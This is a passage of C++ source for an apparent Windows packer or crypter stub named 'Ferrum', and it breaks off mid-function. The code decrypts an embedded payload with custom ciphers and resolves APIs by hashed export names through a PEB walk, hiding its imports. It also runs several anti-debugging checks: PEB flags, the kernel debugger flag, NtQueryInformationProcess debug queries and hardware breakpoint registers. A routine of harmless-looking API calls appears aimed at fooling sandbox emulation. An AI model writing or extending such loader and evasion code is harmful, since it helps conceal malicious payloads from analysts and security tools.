#include <stdint.h>
#include <stddef.h>

#ifndef FERRUM_ANC0
#define FERRUM_ANC0 0x1122334455667788ULL
#endif

#ifndef FERRUM_ANC1
#define FERRUM_ANC1 0x99AABBCCDDEEFF00ULL
#endif

#ifndef FERRUM_HASH_SALT
#define FERRUM_HASH_SALT 0x46455252554D534CULL
#endif

#ifndef FERRUM_TEXT_SEC_HASH
#define FERRUM_TEXT_SEC_HASH 0x0ULL
#endif

#ifndef FERRUM_PACK_MAGIC
#define FERRUM_PACK_MAGIC 0x46455252554D504BULL
#endif

#ifndef FERRUM_H_K32
#define FERRUM_H_K32 0ULL
#endif

#ifndef FERRUM_H_NTDLL
#define FERRUM_H_NTDLL 0ULL
#endif

#ifndef FERRUM_H_IDP
#define FERRUM_H_IDP 0ULL
#endif

#ifndef FERRUM_H_RAF
#define FERRUM_H_RAF 0ULL
#endif

#ifndef FERRUM_H_NQIP
#define FERRUM_H_NQIP 0ULL
#endif

#ifndef FERRUM_TOK_0
#define FERRUM_TOK_0 0xA1B2C3D4E5F60718ULL
#endif

#ifndef FERRUM_TOK_1
#define FERRUM_TOK_1 0x1928374655647382ULL
#endif

#ifndef FERRUM_TOK_2
#define FERRUM_TOK_2 0x718293A4B5C6D7E8ULL
#endif

#ifndef FERRUM_TOK_3
#define FERRUM_TOK_3 0x0F1E2D3C4B5A6978ULL
#endif

extern "C" {
void* __stdcall VirtualAlloc(void* lpAddress, size_t dwSize, uint32_t flAllocationType, uint32_t flProtect);
int __stdcall VirtualProtect(void* lpAddress, size_t dwSize, uint32_t flNewProtect, uint32_t* lpflOldProtect);
int __stdcall VirtualFree(void* lpAddress, size_t dwSize, uint32_t dwFreeType);
void* __stdcall LoadLibraryA(const char* lpLibFileName);
void* __stdcall GetProcAddress(void* hModule, const char* lpProcName);
void __stdcall ExitProcess(uint32_t uExitCode);
void* __stdcall GetModuleHandleW(const uint16_t* lpModuleName);
uint32_t __stdcall GetCurrentProcessId();
uint32_t __stdcall GetCurrentThreadId();
void* __stdcall GetCurrentThread();
int __stdcall GetThreadContext(void* hThread, void* lpContext);
uint64_t __stdcall GetTickCount64();
int __stdcall QueryPerformanceCounter(int64_t* lpPerformanceCount);
void __stdcall GetSystemTimeAsFileTime(uint64_t* lpSystemTimeAsFileTime);
void __stdcall GetSystemInfo(void* lpSystemInfo);
void* __stdcall GetProcessHeap();
void* __stdcall HeapAlloc(void* hHeap, uint32_t dwFlags, size_t dwBytes);
int __stdcall HeapFree(void* hHeap, uint32_t dwFlags, void* lpMem);
uint32_t __stdcall GetLastError();
void __stdcall SetLastError(uint32_t dwErrCode);

int __stdcall GetSystemMetrics(int nIndex);
void* __stdcall GetDesktopWindow();
int __stdcall IsWindow(void* hWnd);
void* __stdcall GetForegroundWindow();
uint32_t __stdcall GetDoubleClickTime();

int32_t __stdcall RegOpenKeyExW(void* hKey, const uint16_t* lpSubKey, uint32_t ulOptions, uint32_t samDesired, void** phkResult);
int32_t __stdcall RegCloseKey(void* hKey);
}

static constexpr uint32_t MEM_COMMIT_V = 0x1000u;
static constexpr uint32_t MEM_RESERVE_V = 0x2000u;
static constexpr uint32_t MEM_RELEASE_V = 0x8000u;
static constexpr uint32_t PAGE_NOACCESS_V = 0x01u;
static constexpr uint32_t PAGE_READONLY_V = 0x02u;
static constexpr uint32_t PAGE_READWRITE_V = 0x04u;
static constexpr uint32_t PAGE_EXECUTE_READ_V = 0x20u;
static constexpr uint32_t PAGE_EXECUTE_READWRITE_V = 0x40u;

#pragma pack(push, 1)
struct DosHdr {
    uint16_t e_magic;
    uint8_t pad[58];
    int32_t e_lfanew;
};

struct FileHdr {
    uint16_t Machine;
    uint16_t NumberOfSections;
    uint32_t TimeDateStamp;
    uint32_t PointerToSymbolTable;
    uint32_t NumberOfSymbols;
    uint16_t SizeOfOptionalHeader;
    uint16_t Characteristics;
};

struct DataDir {
    uint32_t VirtualAddress;
    uint32_t Size;
};

struct OptHdr64 {
    uint16_t Magic;
    uint8_t MajorLinkerVersion;
    uint8_t MinorLinkerVersion;
    uint32_t SizeOfCode;
    uint32_t SizeOfInitializedData;
    uint32_t SizeOfUninitializedData;
    uint32_t AddressOfEntryPoint;
    uint32_t BaseOfCode;
    uint64_t ImageBase;
    uint32_t SectionAlignment;
    uint32_t FileAlignment;
    uint16_t MajorOperatingSystemVersion;
    uint16_t MinorOperatingSystemVersion;
    uint16_t MajorImageVersion;
    uint16_t MinorImageVersion;
    uint16_t MajorSubsystemVersion;
    uint16_t MinorSubsystemVersion;
    uint32_t Win32VersionValue;
    uint32_t SizeOfImage;
    uint32_t SizeOfHeaders;
    uint32_t CheckSum;
    uint16_t Subsystem;
    uint16_t DllCharacteristics;
    uint64_t SizeOfStackReserve;
    uint64_t SizeOfStackCommit;
    uint64_t SizeOfHeapReserve;
    uint64_t SizeOfHeapCommit;
    uint32_t LoaderFlags;
    uint32_t NumberOfRvaAndSizes;
    DataDir DataDirectory[16];
};

struct NtHdr64 {
    uint32_t Signature;
    FileHdr FileHeader;
    OptHdr64 OptionalHeader;
};

struct SecHdr {
    uint8_t Name[8];
    uint32_t VirtualSize;
    uint32_t VirtualAddress;
    uint32_t SizeOfRawData;
    uint32_t PointerToRawData;
    uint32_t PointerToRelocations;
    uint32_t PointerToLinenumbers;
    uint16_t NumberOfRelocations;
    uint16_t NumberOfLinenumbers;
    uint32_t Characteristics;
};

struct ImportDesc {
    uint32_t OriginalFirstThunk;
    uint32_t TimeDateStamp;
    uint32_t ForwarderChain;
    uint32_t Name;
    uint32_t FirstThunk;
};

struct ExpDir {
    uint32_t Characteristics;
    uint32_t TimeDateStamp;
    uint16_t MajorVersion;
    uint16_t MinorVersion;
    uint32_t Name;
    uint32_t Base;
    uint32_t NumberOfFunctions;
    uint32_t NumberOfNames;
    uint32_t AddressOfFunctions;
    uint32_t AddressOfNames;
    uint32_t AddressOfNameOrdinals;
};

struct BaseRelocBlock {
    uint32_t VirtualAddress;
    uint32_t SizeOfBlock;
};

struct FerrumTlsDir64 {
    uint64_t StartAddressOfRawData;
    uint64_t EndAddressOfRawData;
    uint64_t AddressOfIndex;
    uint64_t AddressOfCallBacks;
    uint32_t SizeOfZeroFill;
    uint32_t Characteristics;
};

struct FerrumStubSeal {
    uint64_t marker0;
    uint64_t marker1;
    uint64_t payload_rva;
    uint64_t payload_enc_len;
    uint64_t domain_seed;
    uint8_t sealed_hdr_key[32];
    uint8_t enc_lut[64];
};

struct FerrumPackHeader {
    uint64_t magic;
    uint64_t domain_seed;
    uint32_t compressed_size;
    uint32_t uncompressed_size;
    uint32_t chunk_count;
    uint32_t flags;
    uint8_t base_nonce[16];
    uint8_t split_xor[32];
    uint8_t split_add[32];
    uint8_t split_rot[32];
    uint8_t hdr_digest[32];
};
#pragma pack(pop)

#pragma section(".tls", read, write)
__declspec(allocate(".tls")) volatile uint8_t g_ferrum_tls_slot[8192] = { 1 };

extern "C" {
int _fltused = 0;
extern uint8_t __ImageBase;
uint32_t _tls_index = 0;
extern const FerrumTlsDir64 _tls_used;
const FerrumTlsDir64 _tls_used = {
    (uint64_t)&g_ferrum_tls_slot[0],
    (uint64_t)&g_ferrum_tls_slot[8192],
    (uint64_t)&_tls_index,
    0ULL,
    0u,
    0x400000u
};
}

volatile FerrumStubSeal g_ferrum_seal = {
    FERRUM_ANC0,
    FERRUM_ANC1,
    0ULL,
    0ULL,
    0ULL,
    { 0u },
    { 0u }
};

#pragma comment(linker, "/INCLUDE:_tls_used")

extern "C" __attribute__((naked)) void __chkstk() {
    __asm__ volatile(
        "sub $16, %%rsp\n\t"
        "mov %%r10, (%%rsp)\n\t"
        "mov %%r11, 8(%%rsp)\n\t"
        "xor %%r11, %%r11\n\t"
        "lea 24(%%rsp), %%r10\n\t"
        "sub %%rax, %%r10\n\t"
        "cmovb %%r11, %%r10\n\t"
        "mov %%gs:0x10, %%r11\n\t"
        "cmp %%r11, %%r10\n\t"
        "jae 2f\n\t"
        "and $-4096, %%r10\n\t"
        "1:\n\t"
        "lea -4096(%%r11), %%r11\n\t"
        "orb $0, (%%r11)\n\t"
        "cmp %%r11, %%r10\n\t"
        "jne 1b\n\t"
        "2:\n\t"
        "mov (%%rsp), %%r10\n\t"
        "mov 8(%%rsp), %%r11\n\t"
        "add $16, %%rsp\n\t"
        "ret\n\t"
        ::: "memory"
    );
}

static void zero_mem(void* p, size_t n) {
    volatile uint8_t* d = (volatile uint8_t*)p;
    for (size_t i = 0; i < n; ++i) {
        d[i] = 0u;
    }
}

extern "C" void* memset(void* dst, int val, size_t n) {
    volatile uint8_t* d = (volatile uint8_t*)dst;
    for (size_t i = 0; i < n; ++i) {
        d[i] = (uint8_t)val;
    }
    return dst;
}

extern "C" void* memcpy(void* dst, const void* src, size_t n) {
    volatile uint8_t* d = (volatile uint8_t*)dst;
    const uint8_t* s = (const uint8_t*)src;
    for (size_t i = 0; i < n; ++i) {
        d[i] = s[i];
    }
    return dst;
}

static __forceinline uint64_t rotl64(uint64_t x, uint32_t r) {
    r &= 63u;
    return r ? ((x << r) | (x >> (64u - r))) : x;
}

static __forceinline uint64_t rotr64(uint64_t x, uint32_t r) {
    r &= 63u;
    return r ? ((x >> r) | (x << (64u - r))) : x;
}

static __forceinline uint16_t rotl16(uint16_t x, uint32_t r) {
    r &= 15u;
    return r ? (uint16_t)((x << r) | (x >> (16u - r))) : x;
}

static __forceinline uint8_t rotr8(uint8_t x, uint32_t r) {
    r &= 7u;
    return r ? (uint8_t)((x >> r) | (x << (8u - r))) : x;
}

static __forceinline uint64_t load_le64(const uint8_t* p) {
    return (uint64_t)p[0] | ((uint64_t)p[1] << 8) | ((uint64_t)p[2] << 16) | ((uint64_t)p[3] << 24) |
           ((uint64_t)p[4] << 32) | ((uint64_t)p[5] << 40) | ((uint64_t)p[6] << 48) | ((uint64_t)p[7] << 56);
}

static __forceinline void store_le64(uint8_t* p, uint64_t v) {
    for (int i = 0; i < 8; ++i) {
        p[i] = (uint8_t)(v >> (i * 8));
    }
}

static __forceinline uint16_t load_le16(const uint8_t* p) {
    return (uint16_t)p[0] | ((uint16_t)p[1] << 8);
}

static __forceinline void store_le16(uint8_t* p, uint16_t v) {
    p[0] = (uint8_t)(v & 0xFFu);
    p[1] = (uint8_t)((v >> 8) & 0xFFu);
}

static void sip_round(uint64_t v[4]) {
    v[0] += v[1];
    v[1] = rotl64(v[1], 13) ^ v[0];
    v[0] = rotl64(v[0], 32);
    v[2] += v[3];
    v[3] = rotl64(v[3], 16) ^ v[2];
    v[0] += v[3];
    v[3] = rotl64(v[3], 21) ^ v[0];
    v[2] += v[1];
    v[1] = rotl64(v[1], 17) ^ v[2];
    v[2] = rotl64(v[2], 32);
}

__declspec(noinline) static uint64_t sip_domain_u64(uint64_t seed, uint64_t domain, uint64_t idx) {
    uint64_t k0 = seed ^ 0x4645525253484945ULL;
    uint64_t k1 = rotl64(seed, 23) ^ 0x4C444B5259505431ULL;
    uint64_t v[4] = {
        k0 ^ 0x736F6D6570736575ULL,
        k1 ^ 0x646F72616E646F6DULL,
        k0 ^ domain ^ 0x6C7967656E657261ULL,
        k1 ^ idx ^ 0x7465646279746573ULL
    };
    for (int i = 0; i < 4; ++i) sip_round(v);
    v[2] ^= 0xFFULL;
    for (int i = 0; i < 8; ++i) sip_round(v);
    return v[0] ^ v[1] ^ v[2] ^ v[3];
}

struct ThreeplaneArx {
    uint64_t state[4];
    uint64_t sched[5];
    uint64_t tweak[3];
    uint64_t round_bias;

    void init(const uint8_t key[32], const uint8_t nonce[16], uint64_t domain_seed, uint32_t channel_id) {
        for (int i = 0; i < 4; ++i) sched[i] = load_le64(key + i * 8);
        uint64_t parity_iv = sip_domain_u64(domain_seed, (uint64_t)channel_id, 0x54463235ULL);
        sched[4] = parity_iv ^ sched[0] ^ sched[1] ^ sched[2] ^ sched[3];
        uint64_t t0 = load_le64(nonce);
        uint64_t t1 = load_le64(nonce + 8);
        tweak[0] = t0;
        tweak[1] = t1;
        tweak[2] = t0 ^ t1;
        state[0] = sched[0] ^ t0 ^ sip_domain_u64(domain_seed, 1ULL, (uint64_t)channel_id);
        state[1] = sched[1] ^ t1;
        state[2] = sched[2] ^ rotl64(parity_iv, 19);
        state[3] = sched[3] ^ (t0 ^ t1);
        round_bias = sip_domain_u64(domain_seed, (uint64_t)channel_id ^ 0xAA557733ULL, 9ULL);
        permute(24);
    }

    __declspec(noinline) void permute(size_t rounds) {
        static const uint32_t R[8][2] = {
            {14, 16}, {52, 57}, {23, 40}, {5, 37},
            {25, 33}, {46, 12}, {58, 22}, {32, 32}
        };
        size_t s = 0;
        for (size_t d = 0; d < rounds; ++d) {
            if ((d & 3u) == 0u) {
                state[0] += sched[s % 5];
                state[1] += sched[(s + 1) % 5] + tweak[s % 3];
                state[2] += sched[(s + 2) % 5] + tweak[(s + 1) % 3];
                state[3] += sched[(s + 3) % 5] + (uint64_t)s + (round_bias >> (s & 31u));
                ++s;
            }
            state[0] += state[1];
            state[1] = rotl64(state[1], R[d & 7u][0]) ^ state[0];
            state[2] += state[3];
            state[3] = rotl64(state[3], R[d & 7u][1]) ^ state[2];
            uint64_t tmp = state[1];
            state[1] = state[3];
            state[3] = tmp;
        }
        state[0] += sched[s % 5];
        state[1] += sched[(s + 1) % 5];
        state[2] += sched[(s + 2) % 5];
        state[3] += sched[(s + 3) % 5] + (uint64_t)s;
    }

    void absorb_word(size_t idx, uint64_t word) { state[idx & 3u] ^= word; }
    void squeeze_words(uint64_t out[2]) const {
        out[0] = state[0] ^ state[2];
        out[1] = state[1] ^ state[3];
    }
    void ratchet() {
        state[0] ^= round_bias;
        state[1] = rotl64(state[1], 19);
        permute(16);
    }
};

struct Keccak400Plane {
    uint16_t lanes[25];
    uint16_t iota[20];

    void init(const uint8_t key[32], const uint8_t nonce[16], uint64_t domain_seed, uint32_t channel_id) {
        for (int idx = 0; idx < 20; ++idx) {
            uint64_t w = sip_domain_u64(domain_seed ^ 0x4B343030494F5441ULL, (uint64_t)channel_id, (uint64_t)idx);
            iota[idx] = (uint16_t)((w ^ (w >> 16) ^ (w >> 32)) | 1ULL);
        }
        for (int i = 0; i < 16; ++i) lanes[i] = load_le16(key + i * 2);
        for (int i = 0; i < 8; ++i) lanes[16 + i] = load_le16(nonce + i * 2);
        uint64_t tail = sip_domain_u64(domain_seed, 0x3F1298A4ULL, (uint64_t)channel_id);
        lanes[24] = (uint16_t)(tail ^ (tail >> 16));
        permute(20);
        for (int i = 0; i < 8; ++i) lanes[16 + i] ^= load_le16(key + i * 2);
    }

    __declspec(noinline) void permute(size_t rounds) {
        size_t start = (rounds >= 20u) ? 0u : (20u - rounds);
        for (size_t r = start; r < 20u; ++r) {
            uint16_t c[5], d[5];
            for (int x = 0; x < 5; ++x) {
                c[x] = lanes[x] ^ lanes[x + 5] ^ lanes[x + 10] ^ lanes[x + 15] ^ lanes[x + 20];
            }
            for (int x = 0; x < 5; ++x) {
                d[x] = c[(x + 4) % 5] ^ rotl16(c[(x + 1) % 5], 1);
            }
            for (int y = 0; y < 5; ++y) {
                for (int x = 0; x < 5; ++x) {
                    lanes[x + 5 * y] ^= d[x];
                }
            }
            size_t x = 1, y = 0;
            uint16_t cur = lanes[x + 5 * y];
            for (uint32_t t = 0; t < 24u; ++t) {
                size_t nx = y;
                size_t ny = (2u * x + 3u * y) % 5u;
                size_t nidx = nx + 5u * ny;
                uint16_t tmp = lanes[nidx];
                uint32_t rot = (((t + 1u) * (t + 2u)) / 2u) & 15u;
                lanes[nidx] = rotl16(cur, rot);
                cur = tmp;
                x = nx;
                y = ny;
            }
            for (int yy = 0; yy < 5; ++yy) {
                int base = 5 * yy;
                uint16_t row[5] = { lanes[base], lanes[base + 1], lanes[base + 2], lanes[base + 3], lanes[base + 4] };
                for (int xx = 0; xx < 5; ++xx) {
                    lanes[base + xx] = row[xx] ^ (uint16_t)((uint16_t)(~row[(xx + 1) % 5]) & row[(xx + 2) % 5]);
                }
            }
            lanes[0] ^= iota[r];
        }
    }

    void absorb_word(size_t idx, uint64_t word) {
        size_t base = (idx & 1u) * 4u;
        uint8_t b[8];
        store_le64(b, word);
        for (int k = 0; k < 4; ++k) lanes[base + k] ^= load_le16(b + k * 2);
    }

    void squeeze_words(uint64_t out[2]) const {
        for (int w = 0; w < 2; ++w) {
            uint8_t b[8];
            for (int k = 0; k < 4; ++k) store_le16(b + k * 2, lanes[w * 4 + k]);
            out[w] = load_le64(b);
        }
    }

    void ratchet() {
        for (int i = 0; i < 8; ++i) lanes[i] = 0;
        permute(20);
    }
};

struct KryptDuplex {
    ThreeplaneArx lane_a;
    Keccak400Plane lane_b;

    void init(const uint8_t key[32], const uint8_t nonce[16], uint64_t domain_seed, uint32_t channel_id) {
        lane_a.init(key, nonce, domain_seed, channel_id);
        lane_b.init(key, nonce, domain_seed, channel_id);
    }

    void squeeze_16(uint8_t out[16]) const {
        uint64_t a[2], b[2];
        lane_a.squeeze_words(a);
        lane_b.squeeze_words(b);
        uint64_t w0 = (a[0] ^ b[0]) + (rotl64(a[1], 13) ^ rotr64(b[1], 7));
        uint64_t w1 = (a[1] ^ b[1]) + (rotl64(b[0], 29) ^ rotr64(a[0], 11));
        store_le64(out, w0);
        store_le64(out + 8, w1);
    }

    void step() {
        lane_a.permute(12);
        lane_b.permute(12);
    }

    void absorb_block16(const uint8_t blk[16], uint64_t dom) {
        uint64_t w0 = load_le64(blk) ^ dom;
        uint64_t w1 = load_le64(blk + 8);
        lane_a.absorb_word(0, w0);
        lane_a.absorb_word(1, w1);
        lane_b.absorb_word(0, w0);
        lane_b.absorb_word(1, w1);
        step();
    }

    void absorb_aad(const uint8_t* aad, size_t len) {
        size_t off = 0, idx = 0;
        while (off < len) {
            size_t clen = (len - off > 16u) ? 16u : (len - off);
            uint8_t blk[16];
            zero_mem(blk, 16);
            memcpy(blk, aad + off, clen);
            if (clen < 16u) blk[clen] = 0x80u;
            uint64_t dom = ((uint64_t)idx << 8) ^ (uint64_t)clen ^ 0xA4D00001ULL;
            absorb_block16(blk, dom);
            off += clen;
            ++idx;
        }
    }

    void decrypt_in_place(uint8_t* data, size_t len) {
        size_t off = 0;
        while (off < len) {
            size_t clen = (len - off > 16u) ? 16u : (len - off);
            uint8_t ks[16], absb[16];
            squeeze_16(ks);
            zero_mem(absb, 16);
            for (size_t i = 0; i < clen; ++i) {
                absb[i] = data[off + i];
                data[off + i] ^= ks[i];
            }
            if (clen < 16u) absb[clen] = 0x80u;
            absorb_block16(absb, (uint64_t)clen ^ 0xC1F00002ULL);
            off += clen;
        }
    }

    void finalize_tag(size_t aad_len, size_t ct_len, uint8_t out_tag[16]) {
        uint8_t fin[16];
        store_le64(fin, (uint64_t)aad_len);
        store_le64(fin + 8, (uint64_t)ct_len);
        absorb_block16(fin, 0xF1EA7799ULL);
        lane_a.ratchet();
        lane_b.ratchet();
        squeeze_16(out_tag);
    }

    void clear() { zero_mem(this, sizeof(*this)); }
};

__declspec(noinline) static void ferrum_digest256(const uint8_t* data, size_t len, uint64_t domain_seed, uint32_t channel_id, uint8_t out[32]) {
    uint8_t key[32], nonce[16];
    for (uint64_t i = 0; i < 4; ++i) {
        store_le64(key + i * 8, sip_domain_u64(domain_seed, (uint64_t)channel_id, 0xD16E5700ULL + i));
    }
    store_le64(nonce, sip_domain_u64(domain_seed, 0x4E4F4E43ULL, (uint64_t)channel_id));
    store_le64(nonce + 8, ((uint64_t)len) * 0x9FB21C651E98DF25ULL);
    KryptDuplex* d = (KryptDuplex*)VirtualAlloc(nullptr, sizeof(KryptDuplex), MEM_COMMIT_V | MEM_RESERVE_V, PAGE_READWRITE_V);
    if (!d) {
        zero_mem(key, 32);
        zero_mem(out, 32);
        return;
    }
    d->init(key, nonce, domain_seed, channel_id);
    zero_mem(key, 32);
    d->absorb_aad(data, len);
    d->squeeze_16(out);
    d->lane_a.ratchet();
    d->lane_b.ratchet();
    d->finalize_tag(len, 0, out + 16);
    d->clear();
    VirtualFree(d, 0, MEM_RELEASE_V);
}

static bool ct_eq_16(const uint8_t a[16], const uint8_t b[16]) {
    uint8_t diff = 0;
    for (int i = 0; i < 16; ++i) diff |= (uint8_t)(a[i] ^ b[i]);
    return diff == 0;
}

static bool ct_eq_32(const uint8_t a[32], const uint8_t b[32]) {
    uint8_t diff = 0;
    for (int i = 0; i < 32; ++i) diff |= (uint8_t)(a[i] ^ b[i]);
    return diff == 0;
}

__declspec(noinline) static bool decrypt_aead_chunk(
    const uint8_t key[32],
    const uint8_t nonce[16],
    const uint8_t* aad,
    size_t aad_len,
    uint8_t* data,
    size_t ct_len,
    const uint8_t expected_tag[16],
    uint64_t domain_seed,
    uint32_t channel_id
) {
    KryptDuplex* d = (KryptDuplex*)VirtualAlloc(nullptr, sizeof(KryptDuplex), MEM_COMMIT_V | MEM_RESERVE_V, PAGE_READWRITE_V);
    if (!d) return false;
    d->init(key, nonce, domain_seed, channel_id);
    d->absorb_aad(aad, aad_len);
    d->decrypt_in_place(data, ct_len);
    uint8_t tag[16];
    d->finalize_tag(aad_len, ct_len, tag);
    bool ok = ct_eq_16(tag, expected_tag);
    d->clear();
    VirtualFree(d, 0, MEM_RELEASE_V);
    zero_mem(tag, 16);
    return ok;
}

static uint64_t read_gs64(uint32_t off) {
    if (off == 0x60u) {
        uint64_t v = 0;
        __asm__ volatile("movq %%gs:0x60, %0" : "=r"(v));
        return v;
    }
    if (off == 0x58u) {
        uint64_t v = 0;
        __asm__ volatile("movq %%gs:0x58, %0" : "=r"(v));
        return v;
    }
    return 0;
}

static uint64_t read_rdtsc() {
    uint32_t lo = 0, hi = 0;
    __asm__ volatile("rdtsc" : "=a"(lo), "=d"(hi));
    return ((uint64_t)hi << 32) | (uint64_t)lo;
}

__declspec(noinline) static uint64_t ferrum_fnv_ascii(const char* s) {
    uint64_t h = 0xCBF29CE484222325ULL ^ FERRUM_HASH_SALT;
    while (*s) {
        h ^= (uint8_t)*s++;
        h *= 0x100000001B3ULL;
        h ^= (h >> 33);
    }
    return h;
}

__declspec(noinline) static uint64_t ferrum_fnv_wide_base_ci(const uint16_t* w, uint16_t byte_len) {
    uint16_t chars = byte_len >> 1;
    uint16_t start = 0;
    for (uint16_t i = 0; i < chars; ++i) {
        if (w[i] == (uint16_t)'\\' || w[i] == (uint16_t)'/') {
            start = (uint16_t)(i + 1u);
        }
    }
    uint64_t h = 0xCBF29CE484222325ULL ^ FERRUM_HASH_SALT;
    for (uint16_t i = start; i < chars; ++i) {
        uint8_t c = (uint8_t)(w[i] & 0xFFu);
        if (c >= (uint8_t)'A' && c <= (uint8_t)'Z') c = (uint8_t)(c + 32u);
        h ^= (uint64_t)c;
        h *= 0x100000001B3ULL;
        h ^= (h >> 33);
    }
    return h;
}

__declspec(noinline) static void* resolve_export_by_hash(uint64_t mod_hash, uint64_t proc_hash) {
    const uint8_t* peb = (const uint8_t*)(uintptr_t)read_gs64(0x60u);
    if (!peb) return nullptr;
    const uint8_t* ldr = *(const uint8_t* const*)(peb + 0x18u);
    if (!ldr) return nullptr;
    const uint8_t* head = ldr + 0x20u;
    const uint8_t* cur = *(const uint8_t* const*)head;
    for (uint32_t step = 0; cur && cur != head && step < 256u; ++step) {
        const uint8_t* dll_base = *(const uint8_t* const*)(cur + 0x20u);
        uint16_t full_len = *(const uint16_t*)(cur + 0x38u);
        const uint16_t* full_buf = *(const uint16_t* const*)(cur + 0x40u);
        if (dll_base && full_buf && full_len >= 2u) {
            if (ferrum_fnv_wide_base_ci(full_buf, full_len) == mod_hash) {
                const DosHdr* dos = (const DosHdr*)dll_base;
                if (dos->e_magic != 0x5A4Du || dos->e_lfanew <= 0) return nullptr;
                const NtHdr64* nt = (const NtHdr64*)(dll_base + dos->e_lfanew);
                if (nt->Signature != 0x00004550u || nt->OptionalHeader.NumberOfRvaAndSizes == 0u) return nullptr;
                DataDir exp_dd = nt->OptionalHeader.DataDirectory[0];
                if (exp_dd.VirtualAddress == 0u || exp_dd.Size < sizeof(ExpDir)) return nullptr;
                const ExpDir* exp = (const ExpDir*)(dll_base + exp_dd.VirtualAddress);
                const uint32_t* funcs = (const uint32_t*)(dll_base + exp->AddressOfFunctions);
                const uint32_t* names = (const uint32_t*)(dll_base + exp->AddressOfNames);
                const uint16_t* ords = (const uint16_t*)(dll_base + exp->AddressOfNameOrdinals);
                for (uint32_t i = 0; i < exp->NumberOfNames; ++i) {
                    const char* fn_name = (const char*)(dll_base + names[i]);
                    if (ferrum_fnv_ascii(fn_name) == proc_hash) {
                        uint32_t fn_rva = funcs[ords[i]];
                        if (fn_rva >= exp_dd.VirtualAddress && fn_rva < exp_dd.VirtualAddress + exp_dd.Size) {
                            return nullptr;
                        }
                        return (void*)(dll_base + fn_rva);
                    }
                }
                return nullptr;
            }
        }
        cur = *(const uint8_t* const*)cur;
    }
    return nullptr;
}

__declspec(noinline) static uint64_t warm_host_surface() {
    uint64_t acc = 0;
    void* self_mod = GetModuleHandleW(nullptr);
    acc ^= (uint64_t)(uintptr_t)self_mod;
    acc ^= (uint64_t)GetCurrentProcessId() * 0x9E3779B97F4A7C15ULL;
    acc ^= (uint64_t)GetCurrentThreadId() * 0xBF58476D1CE4E5B9ULL;
    uint64_t si[8];
    zero_mem(si, sizeof(si));
    GetSystemInfo(si);
    acc ^= si[0] ^ si[4];
    uint64_t ft = 0;
    GetSystemTimeAsFileTime(&ft);
    acc ^= ft ^ GetTickCount64();
    int64_t qpc = 0;
    QueryPerformanceCounter(&qpc);
    acc ^= (uint64_t)qpc;
    uint32_t le = GetLastError();
    SetLastError(le);
    acc ^= (uint64_t)GetSystemMetrics(0);
    void* dsk = GetDesktopWindow();
    if (dsk) acc ^= (uint64_t)IsWindow(dsk);
    void* fg = GetForegroundWindow();
    acc ^= (uint64_t)(uintptr_t)fg ^ (uint64_t)GetDoubleClickTime();
    void* hp = GetProcessHeap();
    if (hp) {
        void* p = HeapAlloc(hp, 8u, 64u);
        if (p) {
            *(volatile uint64_t*)p = acc;
            acc ^= *(const volatile uint64_t*)p;
            HeapFree(hp, 0u, p);
        }
    }
    void* hk = nullptr;
    if (RegOpenKeyExW((void*)(uintptr_t)0x80000001ULL, nullptr, 0u, 0x20019u, &hk) == 0 && hk) {
        RegCloseKey(hk);
    }
    return acc;
}

__declspec(noinline) static uint64_t probe_peb_token() {
    uint64_t res = FERRUM_TOK_0 ^ 0x5A3C961F284E1072ULL;
    const volatile uint8_t* peb = (const volatile uint8_t*)(uintptr_t)read_gs64(0x60u);
    if (!peb) return res ^ 0x11223344ULL;
    uint8_t being_dbg = peb[2];
    uint32_t nt_flags = *(const volatile uint32_t*)(peb + 0xBCu);
    uint8_t kd = *(const volatile uint8_t*)(uintptr_t)0x7FFE02D4ULL;
    if ((being_dbg & 1u) == 0u && (nt_flags & 0x70u) == 0u && (kd & 0x03u) == 0u) {
        return FERRUM_TOK_0;
    }
    return res ^ (uint64_t)nt_flags ^ ((uint64_t)being_dbg << 16) ^ ((uint64_t)kd << 24);
}

__declspec(noinline) static uint64_t probe_ntapi_token() {
    typedef int (__stdcall *PFN_Idp)();
    typedef int32_t (__stdcall *PFN_Nqip)(void*, uint32_t, void*, uint32_t, uint32_t*);
    uint64_t bad = FERRUM_TOK_1 ^ 0x3F7A91C0448E1D23ULL;
    PFN_Idp p_idp = (PFN_Idp)resolve_export_by_hash(FERRUM_H_K32, FERRUM_H_IDP);
    PFN_Nqip p_nqip = (PFN_Nqip)resolve_export_by_hash(FERRUM_H_NTDLL, FERRUM_H_NQIP);
    if (!p_idp || !p_nqip) return bad;
    if (p_idp() != 0) return bad ^ 0x101u;
    uint64_t dbg_port = 1ULL;
    uint32_t rlen = 0u;
    int32_t st7 = p_nqip((void*)(intptr_t)-1, 7u, &dbg_port, 8u, &rlen);
    if (st7 != 0 || dbg_port != 0ULL) return bad ^ 0x202u;
    void* dbg_obj = (void*)(uintptr_t)1ULL;
    int32_t st30 = p_nqip((void*)(intptr_t)-1, 30u, &dbg_obj, 8u, &rlen);
    if (st30 == 0 || dbg_obj != nullptr) return bad ^ 0x303u;
    uint32_t dbg_flags = 0u;
    int32_t st31 = p_nqip((void*)(intptr_t)-1, 31u, &dbg_flags, 4u, &rlen);
    if (st31 != 0 || dbg_flags == 0u) return bad ^ 0x404u;
    return FERRUM_TOK_1;
}

__declspec(noinline) static uint64_t probe_hwbp_token() {
    alignas(16) uint8_t ctx_buf[1232];
    zero_mem(ctx_buf, sizeof(ctx_buf));
    *(volatile uint32_t*)(ctx_buf + 0x30u) = 0x00100010u;
    int ok = GetThreadContext(GetCurrentThread(), ctx_buf);
    if (ok == 0) return FERRUM_TOK_2 ^ 0x7711223344556677ULL;
    uint64_t dr0 = *(const volatile uint64_t*)(ctx_buf + 0x48u);
    uint64_t dr1 = *(const volatile uint64_t*)(ctx_buf + 0x50u);
    uint64_t dr2 = *(const volatile uint64_t*)(ctx_buf + 0x58u);
    uint64_t dr3 = *(const volatile uint64_t*)(ctx_buf + 0x60u);
    uint64_t dr7 = *(const volatile uint64_t*)(ctx_buf + 0x70u);
    zero_mem(ctx_buf, sizeof(ctx_buf));
    if ((dr0 | dr1 | dr2 | dr3 | (dr7 & 0xFFULL)) == 0ULL) {
        return FERRUM_TOK_2;
    }
    return FERRUM_TOK_2 ^ dr0 ^ dr1 ^ dr2 ^ dr3 ^ dr7;
}

__declspec(noinline) static uint64_t probe_mem_token() {
    void* probe = VirtualAlloc(nullptr, 4096u, MEM_COMMIT_V | MEM_RESERVE_V, PAGE_READWRITE_V);
    if (!probe) return FERRUM_TOK_3 ^ 0x13572468ACE01357ULL;
    *(volatile uint32_t*)probe = 0x46455252u;
    uint32_t oldp = 0u;
